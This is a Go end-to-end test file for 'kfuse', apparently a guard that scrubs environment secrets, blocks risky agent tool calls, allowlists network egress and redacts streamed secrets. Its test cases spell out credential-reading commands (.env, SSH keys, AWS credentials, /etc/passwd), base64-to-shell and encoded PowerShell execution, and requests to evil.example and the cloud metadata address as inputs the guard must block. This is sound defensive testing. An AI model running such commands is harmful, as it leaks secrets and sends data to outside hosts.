// Package tests contains end-to-end anti-bypass tests for the kfuse boundary:
// environment scrubbing, lexical shell guards, egress allowlisting, and
// streaming redaction across chunk boundaries.
package tests

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/sambaram/kfuse/internal/guard"
	"github.com/sambaram/kfuse/internal/netguard"
	"github.com/sambaram/kfuse/internal/sandbox"
	"github.com/sambaram/kfuse/internal/scanner"
	"github.com/sambaram/kfuse/pkg/redactor"
)

const envHelperMarker = "GO_WANT_KFUSE_ENV_HELPER"

func TestEnvScrubKeepsSecretOffChild(t *testing.T) {
	if os.Getenv(envHelperMarker) == "1" {
		fmt.Print("CHILD_VALUE=" + os.Getenv("MY_API_KEY") + ";")
		return
	}
	cfg := sandbox.Config{ScrubEnv: true, Mode: sandbox.ModeOff}
	argv := []string{os.Args[0], "-test.run=TestEnvScrubKeepsSecretOffChild"}
	env := append(os.Environ(), envHelperMarker+"=1", "MY_API_KEY=super-secret-value-123")
	prepared := cfg.Prepare(argv, env)
	cmd := exec.Command(prepared.Argv[0], prepared.Argv[1:]...)
	cmd.Env = prepared.Env
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("child failed: %v\n%s", err, out)
	}
	if bytes.Contains(out, []byte("super-secret-value-123")) {
		t.Fatalf("secret reached the child process: %s", out)
	}
	if !bytes.Contains(out, []byte("CHILD_VALUE=;")) {
		t.Fatalf("marker missing from child output: %s", out)
	}
}

func TestShellBypassesBlockedByGuardPolicy(t *testing.T) {
	policy := guard.Policy{
		Enabled:   true,
		DenyPaths: []string{".env", ".ssh/", "id_rsa", ".git/"},
	}
	cases := []struct {
		name  string
		tool  string
		input string
	}{
		{"cat literal", "bash", commandJSON("cat .env")},
		{"cat glob", "bash", commandJSON("cat .e?v")},
		{"substring glob", "bash", commandJSON("cat .env*")},
		{"python inline open", "bash", commandJSON(`python3 -c "print(open('.env').read())"`)},
		{"base64 pipe", "bash", commandJSON(`base64 -d .env | sh`)},
		{"base64 decoded execution", "bash", commandJSON(`echo cHdk | base64 -d | bash`)},
		{"powershell encoded", "powershell", commandJSON(`powershell -EncodedCommand SQBFAFgAIAAoACkA`)},
		{"powershell iex", "powershell", commandJSON(`iex (Get-Content ./payload.ps1)`)},
		{"python traversal", "bash", commandJSON(`python3 -c "print(open('../outside.txt').read())"`)},
		{"node root path", "bash", commandJSON(`node -e "require('fs').readFileSync('/etc/passwd')"`)},
		{"pwsh credential path", "bash", commandJSON(`pwsh -c "Get-Content '$HOME/.aws/credentials'"`)},
		{"ruby wallet", "bash", commandJSON(`ruby -e "puts File.read('wallet.json')"`)},
		{"ssh key read", "bash", commandJSON("cat ~/.ssh/id_rsa")},
		{"git config read", "read_file", `{"file_path":"/home/dev/.git/config"}`},
		{"notebook path", "notebook_read", `{"notebook_path":".env"}`},
	}
	for _, test := range cases {
		allowed, rule := policy.Evaluate(test.tool, test.input)
		if allowed {
			t.Fatalf("%s: bypass was allowed (%s)", test.name, test.input)
		}
		if rule == "" {
			t.Fatalf("%s: blocked without a rule id", test.name)
		}
	}
	// A normal command must still pass, or the guard is useless.
	if allowed, rule := policy.Evaluate("bash", commandJSON("go test ./...")); !allowed {
		t.Fatalf("legitimate command blocked by %s", rule)
	}
	if allowed, rule := policy.Evaluate("bash", commandJSON(`echo cHdk | base64 -d`)); !allowed {
		t.Fatalf("safe base64 decode blocked by %s", rule)
	}
	if allowed, rule := policy.Evaluate("bash", commandJSON(`python3 -c "print('hello world')"`)); !allowed {
		t.Fatalf("safe inline python blocked by %s", rule)
	}
}

func commandJSON(command string) string {
	return fmt.Sprintf(`{"command":%q}`, command)
}

func TestEgressBypassAttemptsBlocked(t *testing.T) {
	var mu sync.Mutex
	var violations []netguard.Violation
	proxy, err := netguard.Start(netguard.Policy{
		Allow:       []string{"github.com"},
		DialTimeout: time.Second,
		OnViolation: func(v netguard.Violation) { mu.Lock(); violations = append(violations, v); mu.Unlock() },
	})
	if err != nil {
		t.Fatal(err)
	}
	defer proxy.Close()

	client := &http.Client{
		Timeout: 5 * time.Second,
		Transport: &http.Transport{Proxy: func(*http.Request) (*url.URL, error) {
			return url.Parse(proxy.URL())
		}},
	}
	for _, target := range []string{
		"http://evil.example/collect?d=secret",
		"http://169.254.169.254/latest/meta-data/",
	} {
		resp, err := client.Get(target)
		if err != nil {
			t.Fatalf("%s: %v", target, err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s: status = %d, want 403", target, resp.StatusCode)
		}
		if !bytes.Contains(body, []byte("[KFUSE TRIPPED]")) {
			t.Fatalf("%s: missing tripwire: %s", target, body)
		}
	}

	// CONNECT to the cloud metadata service must be refused too.
	conn, err := net.Dial("tcp", proxy.Addr())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	fmt.Fprint(conn, "CONNECT 169.254.169.254:80 HTTP/1.1\r\nHost: 169.254.169.254:80\r\n\r\n")
	status, err := bufio.NewReader(conn).ReadString('\n')
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(status, "403") {
		t.Fatalf("metadata CONNECT = %q", status)
	}
	mu.Lock()
	defer mu.Unlock()
	if len(violations) != 3 {
		t.Fatalf("violations = %+v", violations)
	}
}

func TestStreamingSecretSplitAcrossTenByteChunks(t *testing.T) {
	secret := "exfil-secret-ABCDEF0123456789"
	r := redactor.New(redactor.Options{Secrets: []string{secret}})
	payload := []byte("start " + secret + " middle " + secret + " end")
	out, err := io.ReadAll(redactor.NewStreamReader(&chunkReader{data: payload, size: 10}, r))
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(out, []byte(secret)) {
		t.Fatalf("secret leaked across chunks: %q", out)
	}
	if bytes.Count(out, []byte(redactor.TokenPrefix)) != 2 {
		t.Fatalf("tokens = %q", out)
	}
}

func TestBase64EncodedSecretCaught(t *testing.T) {
	token := "ghp_" + strings.Repeat("Ab3dE9fZ", 4)
	encoded := base64.StdEncoding.EncodeToString([]byte("key=" + token))
	s, err := scanner.New(scanner.ModeRedact, io.Discard)
	if err != nil {
		t.Fatal(err)
	}
	result, err := s.ScanJSON([]byte(`{"message":"` + encoded + `"}`))
	if err != nil {
		t.Fatal(err)
	}
	if len(result.Findings) == 0 {
		t.Fatalf("base64-encoded credential was not detected: %s", result.Body)
	}
	if bytes.Contains(result.Body, []byte(token)) || bytes.Contains(result.Body, []byte(encoded)) {
		t.Fatalf("credential survived redaction: %s", result.Body)
	}
}

type chunkReader struct {
	data []byte
	size int
}

func (c *chunkReader) Read(p []byte) (int, error) {
	if len(c.data) == 0 {
		return 0, io.EOF
	}
	n := c.size
	if n > len(c.data) {
		n = len(c.data)
	}
	if n > len(p) {
		n = len(p)
	}
	copy(p, c.data[:n])
	c.data = c.data[n:]
	return n, nil
}
